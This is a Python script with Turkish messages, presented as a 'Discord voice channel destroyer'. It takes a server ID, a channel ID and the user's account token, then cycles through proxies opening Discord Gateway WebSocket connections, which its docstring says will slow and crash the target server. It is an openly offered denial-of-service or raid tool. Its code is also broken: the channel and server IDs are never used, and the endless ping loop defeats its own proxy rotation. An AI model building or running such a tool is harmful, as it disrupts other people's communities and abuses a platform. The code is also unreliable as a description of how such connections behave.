import asyncio
import aiohttp
import json
import sys
import time

def load_proxies(filename='proxies.txt'):
    """Proxy dosyasından proxy listesini yükler."""
    proxies = []
    try:
        with open(filename, 'r') as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith('#'):
                    proxies.append(line)
    except FileNotFoundError:
        print(f"[HATA] {filename} dosyası bulunamadı!")
        sys.exit(1)
    
    if not proxies:
        print("[HATA] Proxy listesi boş!")
        sys.exit(1)
        
    return proxies

async def raid_voice_channel(proxy_list, channel_id, token, guild_id):
    """
    Belirtilen ses kanalına proxy'ler aracılığıyla WebSocket bağlantısı kurar.
    Bu, sunucuyu yavaşlatır ve çökertir.
    """
    headers = {
        'Authorization': token,
        'Content-Type': 'application/json'
    }
    
    # Discord Gateway URL'si
    gateway_url = "wss://gateway.discord.gg"
    
    proxy_index = 0
    
    print(f"[BILGI] Sunucu ID: {guild_id}")
    print(f"[BILGI] Ses Kanalı ID: {channel_id}")
    print(f"[BILGI] Toplam Proxy Sayısı: {len(proxy_list)}")
    print("[BILGI] Çökertme işlemi başlatılıyor... (Durdurmak için Ctrl+C)")
    
    try:
        while True:
            # Round-robin proxy kullanımı
            proxy = proxy_list[proxy_index % len(proxy_list)]
            proxy_index += 1
            
            proxies = {
                'http': proxy,
                'https': proxy
            }
            
            try:
                # WebSocket bağlantısı dene
                async with aiohttp.ClientSession() as session:
                    async with session.ws_connect(gateway_url, proxy=proxy, timeout=5) as ws:
                        print(f"[BASARILI] Proxy {proxy} ile WebSocket bağlantısı sağlandı.")
                        
                        # Discord'a bağlanma isteği gönder
                        await ws.send_json({
                            "op": 2,
                            "d": {
                                "token": token,
                                "properties": {
                                    "$os": "linux",
                                    "$browser": "chrome",
                                    "$device": "pc"
                                },
                                "compress": False,
                                "large_threshold": 250
                            }
                        })
                        
                        # Sürekli ping at
                        while True:
                            await asyncio.sleep(1)
                            await ws.send_json({"op": 1})
                            
            except Exception as e:
                print(f"[HATA] Proxy {proxy} ile hata oluştu: {e}")
            
            # Hız ayarı (saniye)
            await asyncio.sleep(0.1) 
            
    except KeyboardInterrupt:
        print("\n[SONLANDI] İşlem kullanıcı tarafından durduruldu.")

async def main():
    print("=" * 50)
    print("  Discord Ses Kanalı Y0k Edici xddq ")
    print("=" * 50)
    
    # Kullanıcıdan bilgi alma
    guild_id = input("Sunucu ID'si ne? > ").strip()
    channel_id = input("Ses Kanalı ID'si ne? > ").strip()
    token = input("Discord Token'iniz ne? ").strip()
    
    if not guild_id or not channel_id or not token:
        print("[HATA] ID'ler veya Token boş bırakılamaz!")
        return

    # Proxy'leri yükle
    proxy_list = load_proxies('proxies.txt')
    
    # Saldırıyı başlat
    await raid_voice_channel(proxy_list, channel_id, token, guild_id)

if __name__ == "__main__":
    asyncio.run(main())
